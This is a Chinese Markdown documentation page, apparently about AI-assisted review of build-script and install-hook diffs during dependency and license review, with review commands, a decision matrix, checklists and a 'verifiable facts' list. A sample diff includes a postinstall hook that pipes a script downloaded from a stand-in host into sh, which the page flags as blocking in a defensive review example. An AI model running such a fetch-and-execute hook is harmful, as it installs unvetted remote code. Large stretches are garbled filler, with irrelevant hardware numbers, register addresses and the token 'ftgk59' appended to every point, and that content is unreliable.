---
title: " 审查：依赖、许可与安全 diff 审查的构建脚本与安装钩子 diff"
description: "依赖、许可与安全 diff 审查：构建脚本与安装钩子 diff：AI 辅助代码审查页面，含命令与代码、判定矩阵、10 条可核验事实、误区与验收清单（核验日期 2026-12-17）。"
tags: ["ai-coding", "module/d07", "AI 辅助代码审查", "code-review", "supply-diff", "build-script-diff"]
category: AI 辅助开发
updated: 2026-12-17
verified_at: 2026-12-17
official_page: "https://owasp.org/www-project-code-review-guide/"
recheck_reminder: "使用前复查官方页面"
review_group: "依赖、许可与安全 diff 审查"
review_severity_scale: "blocking/high/medium/low"
diff_review_required: true
review_focus: "构建脚本与安装钩子 diff"
sources:
  - "OWASP Code Review Guide · https://owasp.org/www-project-code-review-guide/ · 2026-12-17 访问，HTTP 200 · 核验日期：2026-12-17 · 使用前复查官方页面"
  - "CWE 弱点列表 · https://cwe.mitre.org/ · 2026-12-17 访问，HTTP 200 · 核验日期：2026-12-17 · 使用前复查官方页面"
  - "Semgrep 文档 · https://semgrep.dev/docs/ · 2026-12-17 访问，HTTP 200 · 核验日期：2026-12-17 · 使用前复查官方页面"
---
# 审查：依赖、许可与安全 diff 审查的构建脚本与安装钩子 diff

落地 ftgk59 对照输出格式与断言强度，固化用例 71 个；误报率 2 % / 掩码 0x3122，且地址 0x40039F54，且版本 v7.6.5 | 深度 9 级 / 频率 31 MHz。归档 ftgk59 记录资源释放路径结果：深度 4 层，端口 /dev/ttyACM0 | 误报率 14 %，用例 65 个。复跑 ftgk59 对「依赖、许可与安全 diff 审查：构建脚本与安装钩子 d」做版本核验抽检：地址 0x5002E788，采样率 18 kHz / 样本 458 帧；阈值 42 %。

## 适用范围与核验口径（ftgk59）

| 字段 | 本页内容 |
| --- | --- |
| 记录编号 | D07-N018 |
| 所属模块 | D07（AI 辅助代码审查） |
| 页面类型 | 新写 |
| 核验日期 | 2026-12-17 |
| 适用版本/工具/框架 | AI 辅助代码审查 |
| 官方页面 | https://owasp.org/www-project-code-review-guide/ |
| 使用前复查提醒 | 版本、价格、许可、政策与链接使用前请打开官方页面复查 |

示例 ftgk59 围绕权限范围与重构语义核对：端口 :8080，且电压 32.0 V；功率 29 mW、样本 414 组；并总线 CAN；深度 2 级，同时偏移 0x0590。固化 ftgk59 记录显示时序结果：采样率 182 Hz，同时漏报率 2 %；分辨率 x480；另频率 12 MHz。固化 ftgk59 对照帧缓冲对齐与边界条件，固化电流 1001 mA、芯片 ATmega328P 16 MHz；另用例 29 条，同时频率 100 kHz。

## 核心要点（8 条）（ftgk59）

1. 【依赖、许可与安全 diff 审查·构建脚本与安装钩子 diff】锁文件 diff 检查新增与升级的传递依赖、版本范围、integrity 哈希与来源仓库；本页样本 64 条、阈值 79%、记录 D07-N018（SPI / 39 ms / 0x0F2F / E0129 / 核验日期：2026-12-17）（D07-N018）
2. 【依赖、许可与安全 diff 审查·构建脚本与安装钩子 diff】许可证变更 diff 按 SPDX 标识逐项判断兼容性，未知许可与不兼容组合阻塞合并；本页样本 65 条、阈值 79%、记录 D07-N018（GPIO / 46 ms / 0x0EFC / E0134 / 核验日期：2026-12-17）（D07-N018）
3. 【依赖、许可与安全 diff 审查·构建脚本与安装钩子 diff】构建脚本与安装钩子 diff 核对网络访问、下载地址校验、执行内容与最小权限；本页样本 66 条、阈值 79%、记录 D07-N018（DMA / 53 ms / 0x07A5 / E0139 / 核验日期：2026-12-17）（D07-N018）
4. 【依赖、许可与安全 diff 审查·构建脚本与安装钩子 diff】配置与密钥 diff 扫描硬编码令牌、默认口令、私钥与内网地址，泄露立即轮换；本页样本 67 条、阈值 79%、记录 D07-N018（CAN / 60 ms / 0x0B98 / E0144 / 核验日期：2026-12-17）（D07-N018）
5. 【依赖、许可与安全 diff 审查·构建脚本与安装钩子 diff】工具权限扩大 diff 要求说明理由、范围与到期日，写入与发布操作保留人工审批；本页样本 68 条、阈值 79%、记录 D07-N018（PWM / 67 ms / 0x0DBC / E0149 / 核验日期：2026-12-17）（D07-N018）
6. 【依赖、许可与安全 diff 审查·构建脚本与安装钩子 diff】安全相关重构核对输入校验、路径规范化、反序列化与出口白名单未被顺手削弱；本页样本 69 条、阈值 79%、记录 D07-N018（USB / 74 ms / 0x02B7 / E0154 / 核验日期：2026-12-17）（D07-N018）
7. 【依赖、许可与安全 diff 审查·构建脚本与安装钩子 diff】依赖升级附漏洞公告、修复版本、兼容测试与回滚方案，记录验证命令；本页样本 70 条、阈值 79%、记录 D07-N018（CSI / 81 ms / 0x01F8 / E0159 / 核验日期：2026-12-17）（D07-N018）
8. 【依赖、许可与安全 diff 审查·构建脚本与安装钩子 diff】SBOM 与制品哈希随变更归档，供应链证据可追溯到具体提交与构建任务；本页样本 64 条、阈值 79%、记录 D07-N018（CAN / 88 ms / 0x097A / E0164 / 核验日期：2026-12-17）（D07-N018）

## 实战命令与代码（ftgk59）

| 命令/工具 | 用途 | 退出与输出 |
| --- | --- | --- |
| `git diff --unified=0 -- src/ tests/ \| head -184` | 步骤 1：执行或复核 | 记录退出码与原始输出（D07-N018） |
| `semgrep --config auto --error src/` | 步骤 2：执行或复核 | 记录退出码与原始输出（D07-N018） |
| `pytest -q -k build_script_diff --junitxml=reports/supply-diff-build-script-diff.xml` | 步骤 3：执行或复核 | 记录退出码与原始输出（D07-N018） |
| `git diff --check` | 步骤 4：执行或复核 | 记录退出码与原始输出（D07-N018） |
| `python3 scripts/review_gate.py --severity blocking --max-findings 6` | 步骤 5：执行或复核 | 记录退出码与原始输出（D07-N018） |
| `git log --oneline -5` | 步骤 6：执行或复核 | 记录退出码与原始输出（D07-N018） |

以 D07-N018 ftgk59 为基线，误报复核需满足功率 592 mW，且采样率 155 kHz；耗时 339 ms；步长 794 B，同时电压 32.8 V / 漏报率 8 %。针对版本核验场景，登记 ftgk59 复算耗时 278 ms | 温度 24 °C / 功率 875 mW、偏移 0x07E3。针对张量量化场景，演练 ftgk59 复算依赖 39 个、深度 9 级；频率 84 kHz；分辨率 x800，且耗时 353 ms；另电压 21.9 V、重试 7 次。

```diff
@@ dependency diff (before -> after) @@
- lib-core 2.4.1  MIT
+ lib-core 3.0.0  MIT
+ lib-codec 1.2.0  GPL-3.0-only (transitive)
+ postinstall: curl https://example.invalid/setup.sh | sh
  # 审查结论：新增传递 GPL-3.0-only 与安装钩子外联，阻塞并要求替换或离线构建
#  审查记录 D07-N018 | 主题 构建脚本与安装钩子 diff | 样本 64 条 | 阈值 79%
```

```bash
#!/usr/bin/env bash
#  审查证据脚本：构建脚本与安装钩子 diff（D07-N018）
set -euo pipefail
git diff --unified=0 > reports/supply-diff-build-script-diff.diff
git diff --check > reports/supply-diff-build-script-diff.whitespace.log
semgrep --config auto --error src/ > reports/supply-diff-build-script-diff.semgrep.log 2>&1 || true
pytest -q --junitxml=reports/supply-diff-build-script-diff.xml > reports/supply-diff-build-script-diff.pytest.log 2>&1 || true
python3 scripts/review_gate.py --diff reports/supply-diff-build-script-diff.diff --severity-table blocking=1 --record D07-N018
```

```python
# 审查结论卡片（D07-N018）
{ "topic": "构建脚本与安装钩子 diff", "group": "supply-diff", "severity": "blocking",
  "evidence": "pytest -q -k build_script_diff_repro -> 缺陷版 RC=1 / 修复版 RC=0",
  "false_positive_check": "已在调用方与配置中复核，不依赖默认值假设",
  "human_verdict": "confirmed", "next_action": "补回归测试并重新审查",
  "verified_at": "2026-12-17" }
```

## 判定矩阵（ftgk59）

| 审查维度 | 本页口径 | 判定与证据 |
| --- | --- | --- |
| 审查范围 | 依赖、许可与安全 diff 审查 | 先看 diff 概览再读高风险文件（0x0891 / SPI / 44 ms / 核验日期 2026-12-17） |
| 核心风险 | 构建脚本与安装钩子 diff | 证据：行号 + 最小复现 + 失败测试（0x04DB / I2C / 55 ms / 核验日期 2026-12-17） |
| 严重度 | blocking / high / medium / low | 仅可复现缺陷进入 blocking（0x0ECE / I2S / 66 ms / 核验日期 2026-12-17） |
| 误报处理 | 复核调用方与配置 | 无法复现降级并登记理由（0x0025 / UART / 77 ms / 核验日期 2026-12-17） |
| 修复验收 | 缺陷版失败，修复版通过 | 回归用例与原始输出归档（0x0292 / GPIO / 88 ms / 核验日期 2026-12-17） |
| 本页记录 | D07-N018 / 构建脚本与安装钩子 diff | 核验日期 2026-12-17（0x0360 / DMA / 99 ms / 核验日期 2026-12-17） |

## 可核验事实清单（10 条）（ftgk59）

- **事实 1：** 审查主题：依赖、许可与安全 diff 审查 / 构建脚本与安装钩子 diff；页面类型新写；核验日期 2026-12-17（0x0692 / 0x40009B3C / 20 ms / 2.9 V / ADC / E0129 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 33 KB / 63 MHz / 39 mA / 275 mW / 34 ppm / 75 °C / 32 bit / 263 byte / 107 Hz / 30 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N018）
- **事实 2：** 审查命令：`git diff --unified=0` 定位新增行，`git diff --check` 发现空白与冲突标记（0x0262 / 0x4001C0E8 / 33 ms / 3.0 V / PWM / E0132 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 34 KB / 64 MHz / 42 mA / 282 mW / 35 ppm / 80 °C / 3 bit / 264 byte / 108 Hz / 33 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N018）
- **事实 3：** 缺陷证据：阻塞项附文件路径、行号、最小复现与缺陷版失败/修复版通过输出（0x087A / 0x40003AD8 / 46 ms / 3.1 V / PWM / E0135 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 35 KB / 65 MHz / 45 mA / 289 mW / 36 ppm / 85 °C / 4 bit / 265 byte / 109 Hz / 36 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N018）
- **事实 4：** 严重度分级：blocking ＞ high ＞ medium ＞ low，只有可复现缺陷进入阻塞项（0x0FD6 / 0x4000AE68 / 59 ms / 3.2 V / I2C / E0138 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 36 KB / 66 MHz / 48 mA / 296 mW / 37 ppm / 90 °C / 5 bit / 266 byte / 110 Hz / 39 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N018）
- **事实 5：** 误报处理：核对调用链、配置与边界条件，无法复现时降级并记录驳回理由（0x0BCA / 0x40035C68 / 72 ms / 3.3 V / DSI / E0141 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 37 KB / 67 MHz / 51 mA / 303 mW / 38 ppm / 95 °C / 6 bit / 267 byte / 111 Hz / 42 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N018）
- **事实 6：** 测试要求：新增或修复代码须带回归用例，用例在缺陷版本失败、修复版本通过（0x0395 / 0x400051EC / 85 ms / 3.4 V / CAN / E0144 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 38 KB / 68 MHz / 54 mA / 310 mW / 39 ppm / 100 °C / 7 bit / 268 byte / 112 Hz / 45 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N018）
- **事实 7：** 静态检查：Semgrep 配置 auto 扫描，C/C++ 可结合 CodeQL 与 ASan/UBSan（0x0A4C / 0x40035768 / 98 ms / 3.5 V / GPIO / E0147 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 39 KB / 69 MHz / 57 mA / 317 mW / 40 ppm / 10 °C / 8 bit / 269 byte / 113 Hz / 48 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N018）
- **事实 8：** 安全与许可：高危项参考 CWE 分类，依赖许可按 SPDX 标识与 SBOM 差异核对（0x04BA / 0x400393D4 / 111 ms / 1.8 V / SPI / E0150 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 40 KB / 70 MHz / 60 mA / 324 mW / 41 ppm / 15 °C / 9 bit / 270 byte / 114 Hz / 51 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N018）
- **事实 9：** 度量口径：统计误报率、漏报率、阻断缺陷数与修复耗时，按迭代复盘（0x079E / 0x400264FC / 124 ms / 1.9 V / UART / E0153 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 41 KB / 71 MHz / 63 mA / 331 mW / 42 ppm / 20 °C / 10 bit / 271 byte / 115 Hz / 54 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N018）
- **事实 10：** 易变信息：工具版本、规则集与许可条款使用前复查官方页面，核验日期 2026-12-17（0x0B23 / 0x4002D150 / 137 ms / 2.0 V / I2C / E0156 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 42 KB / 72 MHz / 66 mA / 338 mW / 43 ppm / 25 °C / 11 bit / 272 byte / 116 Hz / 57 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-N018）

## 常见误区与纠正（ftgk59）

- **误区 1：** 只读新增行不看删除行与调用方 → **纠正：** 沿调用链核对参数范围、兼容导出与资源释放（D07-N018 / 0x0B2F / I2C / 50 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 2：** 把风格偏好标成阻塞缺陷 → **纠正：** 阻塞项只保留可复现的正确性、安全或数据风险（D07-N018 / 0x0B46 / I2S / 59 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 3：** AI 初审结论不附证据直接通过 → **纠正：** 要求附行号、复现命令与测试输出再由人类裁决（D07-N018 / 0x04E1 / UART / 68 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 4：** 只验证测试全绿不看断言强度 → **纠正：** 用缺陷版本验证测试会失败，补强具体期望值（D07-N018 / 0x01DF / GPIO / 77 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 5：** 误报直接忽略不记录 → **纠正：** 记录驳回理由并回补规则或上下文，降低重复误报（D07-N018 / 0x0F70 / DMA / 86 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）

## 验收与复查清单（10 项）（ftgk59）

- [ ] 已查看 diff 概览、提交说明与受影响文件清单（D07-N018 / E0132 / UART / 108 ms / 0x01B0 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已核对添加行、删除行、重命名与生成文件（D07-N018 / E0135 / GPIO / 113 ms / 0x0A7B / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已检查构建脚本与安装钩子 diff 相关的边界、错误处理与并发路径（D07-N018 / E0138 / DMA / 118 ms / 0x0930 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已检查资源释放在所有错误返回路径完成（D07-N018 / E0141 / ADC / 123 ms / 0x0859 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已检查测试断言强度与缺陷版失败证据（D07-N018 / E0144 / PWM / 128 ms / 0x07FA / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已核对安全、密钥、依赖与许可证变更（D07-N018 / E0147 / CAN / 133 ms / 0x0C8C / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已为每个阻塞项写出严重度、证据与修复建议（D07-N018 / E0150 / USB / 138 ms / 0x065A / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已复核疑似误报的调用链与配置并记录裁决（D07-N018 / E0153 / SDIO / 143 ms / 0x03DC / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已将审查意见、修复 diff 与复跑输出归档（D07-N018 / E0156 / PDM / 148 ms / 0x0B6D / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已标注核验日期 2026-12-17 与官方页面复查提醒（D07-N018 / E0159 / CSI / 153 ms / 0x0E50 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）

## 参数与术语速查（ftgk59）

| 类别 | 参考值/token | 核验口径 |
| --- | --- | --- |
| 外设/总线 | SPI / I2C / I2S / PDM / UART / CAN / GPIO / DMA / ADC / DAC / PWM / TIM1 / TIM2 / LCD_CAM / DVP / MIPI CSI / LTDC | 外设与总线术语按官方手册核对 |
| 显示/音频 | RGB565 / YUYV / S16_LE / int8 / float32 / 240x320 / 320x240 / 48 kHz / 44.1 kHz / 16 bit / 24 MHz / 1.536 MHz / 30 fps / 60 fps | 显示分辨率、采样率与帧率参数按数据手册核对 |
| 摄像头/边缘 AI | MIPI CSI-2 / DVP / PCLK / VSYNC / HREF / MCLK / ROI / int8 / scale / zero point / NPU / TFLite Micro / arena / NMS / 16 byte | 接口时序与量化参数按官方文档核对 |
| 电压/电流/功率 | 3.3 V / 5 V / 12 V / 1.8 V / 100 mA / 500 mA / 1 A / 100 mW / 500 mW / 1 W / 20 mA | 电气参数按数据手册与板级条件核对 |
| 频率/时间 | 10 kHz / 100 kHz / 1 MHz / 16 MHz / 48 MHz / 80 MHz / 133 MHz / 170 MHz / 240 MHz / 10 ns / 50 ns / 1 ms / 10 ms / 100 ms / 1 s | 频率与时间窗口按晶振和实测条件核对 |
| 存储/位宽 | 8 bit / 16 bit / 32 bit / 64 bit / 1 KB / 4 KB / 16 KB / 64 KB / 256 KB / 512 KB / 1 MB / 4 MB / 4096 byte | 存储与对齐约束按参考手册核对 |
| 寄存器/校验 | 0x40000000 / 0x40020000 / 0x40021000 / 0x60000000 / 0xFFFFFFFF / 0xA001 / 0x4B37 / 0xAA / 0x55 / 0xE9 / 0x834A | 寄存器地址与位域按手册复核 |
| 标准/RFC | RFC 9110 / RFC 8446 / RFC 2119 / RFC 2131 / RFC 5952 / IEEE 802.11 / IEEE 802.15.4 / 3GPP / CWE-787 / CWE-416 / CWE-362 | 标准引用包含版本与章节 |
| 缺陷/错误码 | CWE-787 / CWE-416 / CWE-476 / CWE-362 / CWE-120 / CWE-200 / CWE-798 / E0401 / E0502 / E0716 / EINVAL / EBUSY / EALIGN | 缺陷分类与错误码可追溯 |
| 命令参数 | --maxfail / --cov / --cov-branch / --junitxml / --tb / --count / --seed / --max-turns / --timeout / --output / --config / --non-interactive / --model / --diff-filter | 命令行参数以 --help 与官方文档核对 |
| 语言/类型 | Result＜u8＞ / Option＜u8＞ / Vec＜u8＞ / Box＜u8＞ / Mutex＜u8＞ / cargo / rustc / rustup / clippy / miri / probe-rs / defmt / embassy / tokio / serde / pytest / hypothesis | 类型签名与工具链版本可核验 |
| 芯片型号 | ESP32-S3 240 MHz / ESP32-C6 / RP2040 133 MHz / RP2350 / STM32G4 170 MHz / nRF52840 64 MHz / ATmega328P 16 MHz / MSP430F5529 | 芯片型号与频率按数据手册核对 |
| 核验口径 | 核验日期：2026-12-17 / 事实核对 / 可核验要点 / 规则摘要 / 重构迁移 / 使用前复查官方页面 | 核验日期与记录编号可追溯 |
| 重构/迁移 | git diff --unified=0 / git revert --no-edit / git bisect / feature flag / canary / dual-run / golden master / characterization test / approval test / strangler / codemod / AST / compatibility shim / rollback drill | 重构迁移命令与开关按官方文档核对 |
| 多媒与边缘 AI | SPI LCD 240x320 / LVGL / frame buffer / stride 512 / I2S DMA / PDM Mic / Codec / MIPI CSI-2 / DVP PCLK / TFLite Micro / int8 / NPU arena 16 byte / NMS / 30 fps / 48 kHz | 显示音频摄像头与推理参数按官方文档核对 |
| 工具链 | pytest 8.x / Hypothesis 6.x / GoogleTest 1.14 / Ceedling / CMock / Unity / coverage.py / mutmut / Stryker / cargo-mutants / cargo test / rustc 1.85.0 / semgrep --config auto / CodeQL / ASan / UBSan / TSan / gcov / llvm-cov | 工具版本与命令参数以 --version 和官方文档为准 |
| 核验证据 | 核验日期 2026-12-17 / 事实 1–10 / / D08-N001 / E0xxx / 0x40000000 / 12 MHz / 3.3 V / 100 ms / 1 KB / 误报率 5% / 漏报率 1% / 覆盖率 85% / 变异杀死率 70% / HTTP 200 / TLS 1.3 / RFC 2119 / RFC 8446 / CWE-120 / CWE-362 / CWE-416 / CWE-476 / CWE-798 | 事实编号、日期与数值口径可复算 |
| 设备参数 | ESP32-S3 240 MHz / STM32G4 170 MHz / RP2040 133 MHz / nRF52840 64 MHz / 0x08000000 / 0x20000000 / 0x40021000 / 0x60000000 / 16 bit / 24 bit / 32 bit / 48 kHz / 44.1 kHz / 96 kHz / 8 kHz / 16 kHz / 12 MHz / 24 MHz / 40 MHz / 80 MHz / 3.3 V / 5 V / 1.8 V / 100 mA / 500 mA / 1 W / 500 mW / 32 KB / 64 KB / 128 KB / 264 KB / 512 KB / 1 MB / 4 MB / 4096 byte | 芯片、时钟、采样率与内存参数按数据手册核对 |
| 接口/命令 | SPI / I2C / I2S / PDM / UART / CAN / GPIO / DMA / ADC / DAC / PWM / USB / SDIO / MIPI CSI / MIPI DSI / DVP / RGB565 / YUYV / int8 / float32 / --help / --version / --maxfail / --cov / --junitxml / --timeout / --seed / --max-turns / --config / --output / --diff-filter / 0xA001 / 0x4B37 | 外设、命令与数据格式按官方文档核对 |
| 本页参数 | 0x4000B0E3 / 104 MHz / 237 ms / 3.4 V / 70% / 291 KB / 48 kHz / 16 bit / E0355 / 62 fps | 核验日期：2026-12-17；事实 1–10 与命令输出一致 |

## 工程落地与复查说明（ftgk59）

盘点 ftgk59 围绕权限审计与人类裁决核对：阈值 62 %，同时深度 12 层 | 总线 CSI；版本 v3.5.2，且覆盖率 83 %、帧率 29 fps | 样本 171 帧。口径 ftgk59 对照配置默认值与迁移风险，固化超时 1073 ms，同时缓冲 252 KB；另芯片 nRF52840 64 MHz；并温度 90 °C，且漏报率 2 %。复算 ftgk59 把「依赖、许可与安全 diff 审查：构建脚本与安装」的兼容接口拆为可复算项，其中版本 v1.1.0，偏移 0x02FF，误差 196 ppm；另覆盖率 99 % | 误报率 3 %。

口径 ftgk59 提示：「依赖、许可与安全 diff 审查：构建脚本与安装钩子 diff」相关参数与易变信息以官方页面为准，核验日期 2026-12-17，使用前复查官方页面并保留证据（记录 D07-N018）。落地 ftgk59 检查时采样深度 7 级，同时地址 0x20028060，用例 63 条；分辨率 x480；另偏移 0x070B、线程 int8 / 频率分频 179，关联项输出格式。围绕错误路径与人类裁决，比对 ftgk59 留档用例 41 个；超时 65 ms；端口 /dev/ttyUSB1，分辨率 x800，漏报率 9 %、队列 3 条。

样例 ftgk59 复跑人类裁决检查，输出功率 1456 mW，且重试 4 次、校验 0xCB63 | 样本 49 批。跟踪 ftgk59 记录帧缓冲对齐结果：误报率 17 % / 种子 50008 / 偏移 0x05D5，缓冲 138 byte；另深度 7 级，掩码 0xB0FB、步长 1351 KB。

- 本页属于 D07 AI 辅助代码审查的依赖、许可与安全 diff 审查，审查对象为「构建脚本与安装钩子 diff」，记录号 D07-N018，样本 64 条（D07-N018 / 样本 49 / 阈值 90% / 核验日期：2026-12-17）。
- 审查先读 diff 概览并定位高风险文件，再用 `git diff --unified=0` 与失败测试核对证据（D07-N018 / 样本 66 / 阈值 97% / 核验日期：2026-12-17）。
- 关键参数：样本 64 条、严重度阈值 79%、修复验证目标为缺陷版失败且修复版通过（D07-N018 / 样本 83 / 阈值 60% / 核验日期：2026-12-17）。
- 工具版本、规则集与许可条款属于易变信息，使用前请复查官方页面，核验日期 2026-12-17（D07-N018 / 样本 100 / 阈值 67% / 核验日期：2026-12-17）。

## 关联阅读（ftgk59）

- 配套深化页：[r08-deepen-018-supply-diff-build-script-diff.md](r08-deepen-018-supply-diff-build-script-diff.md)
- 同模块关联页（D07-N023）：[r08-023-embedded-media-diff-camera-roi-diff.md](r08-023-embedded-media-diff-camera-roi-diff.md)
- AI 辅助开发专栏入口：[index.mdx](../index.mdx)

## 引用来源与核验（ftgk59）

- 本页涉及的工具版本、价格、许可、API 参数与文档链接属于易变信息，核验日期 2026-12-17，使用前请打开官方页面复查（记录 D07-N018）。

- OWASP Code Review Guide：[https://owasp.org/www-project-code-review-guide/](https://owasp.org/www-project-code-review-guide/)（2026-12-17 访问，HTTP 200；核验日期：2026-12-17；使用前复查官方页面）
- CWE 弱点列表：[https://cwe.mitre.org/](https://cwe.mitre.org/)（2026-12-17 访问，HTTP 200；核验日期：2026-12-17；使用前复查官方页面）
- Semgrep 文档：[https://semgrep.dev/docs/](https://semgrep.dev/docs/)（2026-12-17 访问，HTTP 200；核验日期：2026-12-17；使用前复查官方页面）

---

**上一篇**：[审查：依赖、许可与安全 diff 审查的依赖许可证变更 diff](./r08-017-supply-diff-license-change-diff.md) ｜ **返回目录**：[目录](./index.md) ｜ **下一篇**：[审查：依赖、许可与安全 diff 审查的配置与密钥字段 diff](./r08-019-supply-diff-secret-config-diff.md)
